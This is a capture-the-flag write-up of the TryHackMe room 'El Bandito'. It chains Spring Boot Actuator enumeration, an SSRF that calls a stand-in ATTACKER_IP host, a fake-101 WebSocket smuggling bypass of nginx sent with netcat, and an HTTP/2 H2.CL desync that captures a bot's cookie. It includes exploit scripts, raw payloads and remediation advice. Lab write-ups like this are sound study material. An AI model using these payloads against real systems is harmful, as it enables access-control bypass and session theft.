# El Bandito

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Hard |
| **Category** | Web: request smuggling |
| **Date** | 23 December 2026 |
| **Techniques** | Spring Boot Actuator enumeration, SSRF, WebSocket request smuggling, HTTP/2 desync (H2.CL) |
| **Tools** | nmap, Firefox DevTools, curl, netcat, Python 3, Burp Suite Repeater |

> Flags, the recovered password and session cookies are redacted. All testing was done against the TryHackMe lab machine.

## 1. Summary

El Bandito runs two separate web applications, each behind its own proxy. Both flags come from the proxy and the backend disagreeing about what a connection or request contains.

1. **Port 8080:** nginx blocks sensitive routes of a Spring Boot application. An SSRF in `/isOnline` made the backend return an attacker-controlled `101 Switching Protocols`. nginx then treated the connection as a WebSocket and stopped filtering it, which exposed `/admin-flag` and `/admin-creds`.
2. **Port 80 (HTTPS):** the recovered credentials gave access to a chat application served over HTTP/2. An H2.CL desync left a half-finished chat message on the backend connection. Another user's request completed it, so their cookie was stored in the chat.

### Attack chain

```text
/mappings exposed ──> /admin-flag, /admin-creds (403 from nginx)
                              │
/isOnline SSRF ──> fake 101 ──> WebSocket tunnel ──> FLAG 1 + credentials
                                                              │
                                             chat login on port 80 (HTTP/2)
                                                              │
                         H2.CL desync ──> victim request stored in chat ──> FLAG 2
```

### Findings

| # | Finding | Location | Severity |
|---|---|---|---|
| 1 | Actuator endpoints exposed without authentication | `:8080/mappings`, `/heapdump`, `/configprops` | Medium |
| 2 | Server-side request forgery | `:8080/isOnline?url=` | High |
| 3 | Access control bypass via WebSocket smuggling | `:8080` | Critical |
| 4 | Plaintext credentials returned by an endpoint | `:8080/admin-creds` | High |
| 5 | HTTP/2 request smuggling (H2.CL) | `:80` | Critical |

Severities are my own assessment.

## 2. Setup

```bash
echo "TARGET_IP bandito.public.thm" >> /etc/hosts
```

`TARGET_IP` is the lab machine and `ATTACKER_IP` is the AttackBox.

## 3. Reconnaissance

| Port | Service | Notes |
|---|---|---|
| 22 | SSH | |
| 80 | HTTPS | Speaks TLS despite the port number, `server: El Bandito Server` |
| 631 | CUPS | Not needed |
| 8080 | nginx | Bandit-Coin website |

### Port 8080

The token burn form on `/burn.html` led nowhere, but the browser's Network tab showed two useful things:

- `app.js` was missing and returned a 110-byte **JSON** error instead of an HTML page.
- The page tried to open a WebSocket at `/ws`, and it failed.

Requesting the missing file directly identified the backend:

```bash
curl -i http://bandito.public.thm:8080/app.js
```

```text
X-Application-Context: application:8081

{"timestamp":...,"status":404,"error":"Not Found","message":"No message available","path":"/app.js"}
```

This is the default Spring Boot error format. The `X-Application-Context` header is typical of Spring Boot 1.x, where the actuator endpoints sit at the web root instead of under `/actuator/`. It also suggests that the application listens on 8081 behind nginx.

## 4. Flag 1: WebSocket request smuggling

### 4.1 Actuator enumeration

```bash
for e in mappings env trace health info beans metrics dump heapdump configprops autoconfig; do
  printf "%-12s " $e
  curl -s -o /dev/null -w "%{http_code} %{size_download}B\n" http://bandito.public.thm:8080/$e
done
```

| Endpoint | Status | Endpoint | Status |
|---|---|---|---|
| `mappings` | **200** | `env` | 403 |
| `health` | **200** | `trace` | 403 |
| `info` | **200** | `beans` | 403 |
| `heapdump` | **200** | `metrics` | 403 |
| `configprops` | **200** | `dump` | 403 |
| | | `autoconfig` | 403 |

`/mappings` lists every route in the application:

```bash
curl -s http://bandito.public.thm:8080/mappings | grep -oE '/[A-Za-z-]*(admin|isOnline)[A-Za-z-]*' | sort -u
```

```text
/admin-creds
/admin-flag
/isOnline
```

Both admin routes returned `403 Forbidden` with an nginx HTML page. The block therefore came from the proxy, not from the application, so getting past nginx would be enough.

### 4.2 Confirming the SSRF

`/isOnline` takes a `url` parameter and requests it from the server side. With a listener running on the AttackBox:

```bash
python3 -m http.server 8000
```

```bash
curl -i "http://bandito.public.thm:8080/isOnline?url=http://ATTACKER_IP:8000"
```

The listener received a `GET /` from the target, which confirmed the SSRF.

### 4.3 Why this bypasses nginx

nginx turns a proxied connection into a raw tunnel when the client asks for an upgrade **and** the backend answers `101 Switching Protocols`. After that it no longer inspects requests on the connection.

The backend here does not speak WebSocket, so it would normally never send a `101`. However, `/isOnline` passes on the status code of the URL it checks. Pointing it at a server that answers `101` makes nginx open the tunnel, while the backend still treats the connection as ordinary HTTP and answers the next request on it.

### 4.4 Fake WebSocket server

[`scripts/El-Bandito-fake-websocket-server.py`](scripts/El-Bandito-fake-websocket-server.py):

```python
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_GET(self):
        self.send_response(101)
        self.end_headers()


ThreadingHTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

**What went wrong first:** the first version used the single-threaded `HTTPServer`. An earlier test connection kept it busy, so the backend ran into a `SocketTimeoutException` and returned `500` instead of `101`. No tunnel opened and nginx blocked the second request as usual. `ThreadingHTTPServer` fixed it.

### 4.5 Exploitation

Two requests are sent over the same TCP connection. The first opens the tunnel and the second goes straight to Spring:

```bash
(printf 'GET /isOnline?url=http://ATTACKER_IP:8000 HTTP/1.1\r\nHost: bandito.public.thm:8080\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\n\r\n'; sleep 2; printf 'GET /admin-flag HTTP/1.1\r\nHost: bandito.public.thm:8080\r\n\r\n'; sleep 3) | nc bandito.public.thm 8080
```

```text
HTTP/1.1 101
Server: nginx
Connection: upgrade
X-Application-Context: application:8081

HTTP/1.1 200
X-Application-Context: application:8081
Content-Type: text/plain

THM{:::MY_DECLINATION:[REDACTED]:::}
```

The second response has no `Server: nginx` header, which shows that it came directly from the backend.

> **Note:** the raw output contains a backslash (`\'`) as an escape character. It is not part of the answer.

Changing the second path to `/admin-creds` returned the credentials for the next stage:

```text
username:hAckLIEN password:[REDACTED]
```

## 5. Flag 2: HTTP/2 desync (H2.CL)

### 5.1 The chat application

The credentials worked at `https://bandito.public.thm:80/access` and led to a chat at `/messages`. The Network tab showed how it works:

| Endpoint | Method | Purpose |
|---|---|---|
| `/getMessages` | GET | Returns all stored messages as JSON |
| `/send_message` | POST | Stores the `data` parameter as a message |

Two details made it a good smuggling target:

- The front end speaks **HTTP/2**. If it downgrades requests to HTTP/1.1 for the backend, the two sides can disagree on where a request ends. The `age` header also pointed to a caching proxy in front.
- The application **stores text and displays it again**, so a captured request can be read afterwards.

### 5.2 Why the desync works

HTTP/2 has its own framing, so the front end knows the real body length without `Content-Length`. If it copies a false `Content-Length: 0` into the downgraded request, the backend considers the request finished after the headers. It then reads the body as the start of a **new** request.

The smuggled request is a `POST /send_message` that announces 700 bytes but only supplies `data=`. The backend waits for the rest, and the next request on that connection fills it in.

### 5.3 Exploitation

Burp Repeater settings:

- Target `https://bandito.public.thm:80`
- Protocol **HTTP/2** (Inspector > Request attributes)
- **Update Content-Length** disabled, otherwise Burp corrects the `0`

```http
POST / HTTP/2
Host: bandito.public.thm:80
Cookie: session=[REDACTED]
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

POST /send_message HTTP/1.1
Host: bandito.public.thm:80
Cookie: session=[REDACTED]
Content-Type: application/x-www-form-urlencoded
Content-Length: 700

data=
```

Nothing may follow `data=`, not even a line break. After sending it, I closed the chat and waited, because refreshing too early would have captured my own request instead of the victim's.

### 5.4 Result

The request of a headless Chrome bot appeared as a chat message:

```text
GET /access HTTP/1.1
host: bandito.public.thm:80
user-agent: Mozilla/5.0 (X11; Linux x86_64) ... HeadlessChrome/122.0.6261.128 ...
cookie: flag=THM{¡!¡RIGHT_ASCENSION_[REDACTED]!¡!}
X-Forwa
```

The message stops at `X-Forwa` because the announced 700 bytes were used up. A smaller value could have cut off the cookie. A larger one could have left the request waiting for more data.

## 6. Remediation

| Finding | Recommendation |
|---|---|
| Exposed actuator | Disable unused endpoints, require authentication, and bind management endpoints to an internal interface. Upgrade from Spring Boot 1.x, which is end of life. |
| SSRF | Only allow a fixed list of hosts, block internal ranges, and never pass on the upstream status code. |
| WebSocket smuggling | Only forward `Upgrade` headers on real WebSocket routes. Enforce authorization in the application, not only in nginx. |
| Plaintext credentials | Remove the endpoint, rotate the password, and store passwords only as hashes. |
| H2.CL desync | Use HTTP/2 end to end where possible. Otherwise reject requests whose `Content-Length` does not match the actual body, and keep the proxy patched. |
| Cookie theft | Fixing the desync is what matters. `HttpOnly` does not help, because the cookie is taken from the request itself and not through JavaScript. |

## 7. Lessons learned

- **Small oddities matter.** A JSON error for a missing `.js` file revealed the whole backend.
- **Check who sends the 403.** A block from the proxy can be bypassed, while a check in the application would have held.
- **SSRF is more than internal port scanning.** Controlling only the status code was enough here.
- **A feature that stores input can become a place to read stolen requests.**
- **Tool defaults can break an attack.** Burp's automatic `Content-Length` and HTTP/1 setting both had to be changed.

**Easter egg:** the flags are a declination and a right ascension. Together they point close to the Hubble Deep Field North, which fits the story of El Bandito escaping to another galaxy.

## References

- [TryHackMe: El Bandito](https://tryhackme.com/room/elbandito)
- [PortSwigger: HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger: Advanced request smuggling (HTTP/2)](https://portswigger.net/web-security/request-smuggling/advanced)

---

<div align="center">

**Author**

Gresa Hisa

</div>
